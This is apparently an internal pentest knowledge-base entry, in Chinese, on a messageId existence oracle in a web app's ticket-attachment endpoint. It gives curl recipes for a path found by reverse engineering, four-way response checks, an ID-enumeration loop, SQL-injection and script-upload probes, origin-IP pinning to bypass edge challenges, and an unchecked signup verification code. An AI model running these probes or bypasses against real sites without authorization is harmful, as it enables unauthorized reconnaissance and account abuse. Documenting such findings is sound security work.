# 工单附件下载端点 messageId 四态存在性 oracle

> 与同站 `GET /api/tickets/{id}` 三态 oracle 是**两条不同的面**：那条按 ticketId 判定工单是否存在（并泄露附件对象键），本条按 **messageId** 判定"某条工单消息是否存在、是否带附件"，且给出了此前逆向漏掉的真实附件下载路径。

## 一、结论

`GET /api/ticket-attachments/{messageId}/{index}` 对**非属主**存在三态可区分响应，加上未登录基线共四态：

| 身份 | 目标 | 响应 |
|---|---|---|
| 属主 | 存在且带附件 | `200` + `content-type: text/plain` + `nosniff`，回附件原文 |
| 非属主 | 消息存在且有附件 | `403` `{"success":false,"message":"无权访问"}` |
| 非属主 | 消息存在但无该索引附件 | `404` `{"success":false,"message":"附件不存在"}` |
| 非属主 | 消息不存在 | `404` `{"success":false,"message":"消息不存在"}` |
| 无 Cookie | 任意 | `401` `{"success":false,"message":"请先登录"}` |

三种非属主分支**状态码 + 文案 + 字节数全部可区分** ⇒ 构成 messageId 存在性 oracle：任意自注册账号可零成本逐号枚举全站工单消息总量与附件分布。

同时该端点**强制** `content-type: text/plain` + `x-content-type-options: nosniff` + `content-disposition: inline`，上传时声明 `text/html` 也不会被继承 ⇒ 上传点的 **stored output encoding validation 在下载侧被封死**（阴性结论，同样值得记）。

## 二、前置条件

- 一个**自注册普通账号**的会话 Cookie（该站注册零成本；两个非属主账号用于交叉复核）。
- 一个已知存在的 `messageId` 作基准点：用自己账号给自己工单回一条带附件的消息即可得到。
- 边缘有质询层时：`curl --noproxy '*' --resolve <host>:443:<源站IP>` 直连源站，或换同 deployment 的默认部署域。
- 请求节奏 ≥2s，避免把限流误判成业务分叉。

## 三、步骤 0：把真实路径从 Next.js chunk 里逆出来（关键，容易走错）

这个端点此前一整轮没找到，是因为**候选路径全部猜错**（`/api/tickets/{id}/attachments`、`/api/attachments/{aid}` 等 7 个全 404）。

正确的做法是下载 App Router 的页面 chunk 再 grep：

```bash
# 页面 chunk 路径形如：
#   /_next/static/chunks/app/dashboard/tickets/%5Bid%5D/page-<hash>.js
grep -o '"/api/ticket-attachments/".concat([^;]*' page-*.js
# → "/api/ticket-attachments/".concat(e.id,"/").concat(i)
```

⇒ 真实路径 `/api/ticket-attachments/{messageId}/{index}`，**首参是 messageId 不是 ticketId**，第二参是附件序号（0 起）。这一步写进方法论：凡是"猜了七八个路径全 404"的情况，停止猜，去读 chunk。

## 四、步骤 1：造基准点（属主身份）

```bash
curl -sS --noproxy '*' -H "Cookie: <本人会话>" \
  -X POST "https://<target>/api/tickets/<自有ticketId>/reply" \
  -F 'content=ct probe' \
  -F 'attachments=@probe.txt;filename=probe.html.txt;type=text/plain'
# 200 {"success":true,"data":{"messageId":7379,"ticketId":2632,"createdAt":"..."}}
```

拿到 messageId 后立刻记下，后续所有判定都以它为"确定存在且带附件"的锚点。

## 五、步骤 2：四态判定

```bash
H=https://<target>; A='<属主 Cookie>'; B='<非属主 Cookie>'

# (a) 属主正控 —— 应回原文，并核对响应头
curl -sS -D - --noproxy '*' -H "Cookie: $A" "$H/api/ticket-attachments/7378/0"
#   HTTP/1.1 200 OK
#   content-type: text/plain
#   x-content-type-options: nosniff
#   content-disposition: inline; filename="probe.html.txt"
#   probe-body

# (b) 非属主 + 存在且带附件
curl -sS --noproxy '*' -H "Cookie: $B" "$H/api/ticket-attachments/7378/0"
#   403 {"success":false,"message":"无权访问"}

# (c) 非属主 + 消息存在但无该索引附件
curl -sS --noproxy '*' -H "Cookie: $B" "$H/api/ticket-attachments/7325/0"
#   404 {"success":false,"message":"附件不存在"}

# (d) 非属主 + 消息不存在
curl -sS --noproxy '*' -H "Cookie: $B" "$H/api/ticket-attachments/999999/0"
#   404 {"success":false,"message":"消息不存在"}

# (e) 未登录基线
curl -sS --noproxy '*' "$H/api/ticket-attachments/7378/0"
#   401 {"success":false,"message":"请先登录"}
```

判据（顺序不能乱）：

1. 先确认 (c) 与 (d) **两者都是 404 但 message 文案不同**——这是 oracle 成立的核心；(b) 的 403 只是补强。
2. 用**两个不同非属主账号 × 3 轮**复核三态稳定，排除缓存/偶发。
3. (e) 用来排除"任何人可读附件"的误判——有 401 说明是应用层鉴权，不是统一拦截层放行。

## 六、步骤 3：存储型 output encoding validation 阴性验证（顺手封死一个面）

上传时**故意**声明 HTML，看下载侧是否跟随：

```bash
# 上传：filename 用 .html.txt，Content-Type: text/html，内容含 <script>
-F 'attachments=@xss.html.txt;filename=xss.html.txt;type=text/html'
# 内容：<script>document.title=1</script><b>x</b>
```

下载侧实测仍返回：

```
content-type: text/plain
x-content-type-options: nosniff
```

⇒ `stored output encoding validation` 不成立。**写报告时要把这条阴性明确写出来**，避免下一个 worker 重复投入（也更符合"不超卖"）。

## 七、步骤 4：枚举（估量级，别全量爬）

```bash
for id in $(seq 7300 7400); do
  r=$(curl -sS --noproxy '*' -H "Cookie: $B" "$H/api/ticket-attachments/$id/0")
  echo "$id $r"; sleep 2
done
```

判读：`403 无权访问` = 存在且带附件；`404 附件不存在` = 存在但该索引无附件；`404 消息不存在` = 空洞。据此可估算全站工单消息总量与带附件比例。

## 八、参数面测试（阴性，已做）

```bash
/api/ticket-attachments/0'/0          → 400 {"message":"无效的附件索引"}
/api/ticket-attachments/0 AND 1=1/0   → 400 同上
/api/ticket-attachments/-1/0          → 400 同上
/api/ticket-attachments/0x1234/0      → 404 「附件不存在」（十六进制被接受，属正常解析）
```

⇒ 首参不接受注入（落 400 索引校验），第二参也有强校验，没有 SQL/驱动回显。

## 九、影响与定性

- **已坐实**：非属主可区分「消息存在且有附件 / 存在但无附件 / 不存在」三种状态，形成 messageId 存在性 oracle；配合零成本自注册，可批量枚举全站工单消息规模。
- **未坐实**：非属主访问任何存在的附件一律 403，响应体**不含任何他人数据**（无文件名、无大小、无内容）。所以**不是 IDOR、不是访问控制验证读取**，只有 1 bit 存在性。
- 定级：**low**（信息泄露中的最低档）。若哪天非属主能拿到 200，则立刻升级为 IDOR/横向读取，另立条。

## 十、失败 / 误判的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 七个候选路径全 404 | 路径猜错了。去 `/_next/static/chunks/app/**/page-*.js` 里 grep `/api/` 拼装逻辑，首参往往不是你想的那个 id |
| 所有 id 都回同一文案 | 三态不可区分 ⇒ oracle 不成立 |
| 403 但响应体很大且含附件元数据 | 那是真的访问控制验证读取，等级要上调；本条 403 是空 data |
| 所有请求都被挑战页拦住 | 换默认部署域或 `--resolve` 钉源站 IP |
| 上传后下载没反应 | 附件异步落盘，稍等或重取消息详情拿 messageId |
| 下载侧回 `application/octet-stream` + 强制下载 | 那 output encoding validation 同样不成立，但判据换成 `Content-Disposition: attachment`，不要写成"可 output encoding validation" |
| 只有两态（附件不存在 / 消息不存在） | 403 分支依赖"存在且带附件"的样本消息，历史样本被服务端清理后就只剩两支 —— 不算 oracle 失效，2026-11-11 复测即此情形 |

## 十一、与同站其它条目的关系

- `GET /api/tickets/{id}`（ticketId 三态 + 附件对象键命名泄露）：**另一条面**，判定的是工单而不是消息。
- 本条修正了此前"未取得任何附件下载链接"的结论：真实下载路径存在，只是当时没从 chunk 里逆出来。
- 开号链（一次邮箱发码 → verify-email → signup → login 换 Supabase 会话）：见 kb#27260；边缘质询换域：见 kb#27256。

## 十二、2026-11-11 现场复测（同一 code 合并）

同一端点在次日的验证轮中复现成立，且补充了两点：

1. **两态仍可分**（403 分支的样本消息 7378/7325 已被服务端清理，故只剩两支）：
   - `GET /1/0`（带非属主 Cookie）→ `404 45B {"success":false,"message":"附件不存在"}` ⇒ messageId=1 存在
   - `GET /2/0` → 同上 ⇒ messageId=2 存在
   - `GET /999999/0` → `404 45B {"success":false,"message":"消息不存在"}` ⇒ 不存在
   - `GET 7378/0`、`7325/0` → `404 「消息不存在」`（历史样例已清理）
   - 无 Cookie `GET /7378/0` → `401 42B {"success":false,"message":"请先登录"}`
   ⇒ 401 / 「附件不存在 45B」/「消息不存在 45B」三态可分，**逐整数枚举即可还原全站工单消息总量与编号分布**。
2. **开号链在旧会话全失效后仍可复活**：注册链不校验验证码内容（`code=999999` 从未下发仍 `200 注册成功`，返回 user id/referralCode），实测 4 步即可拿到可用的非属主会话 ⇒ oracle 对任意人持续开放。
3. 会话台账（供判定"是否需要重新开号"）：多条历史会话已 401，其中一条的 `refresh_token` 打 Supabase 返回 `400 refresh_token_not_found`（刷新也被回收，旧会话不可复活）⇒ 直接重新走注册链，别在刷新上耗时间。

利用上限不变：非属主一律 403/404、响应体无任何业务数据；`index` 非数字 → 400；`0x1234` 归一为 16；下载侧 `text/plain + nosniff`；端点只接受 GET（无写入面）。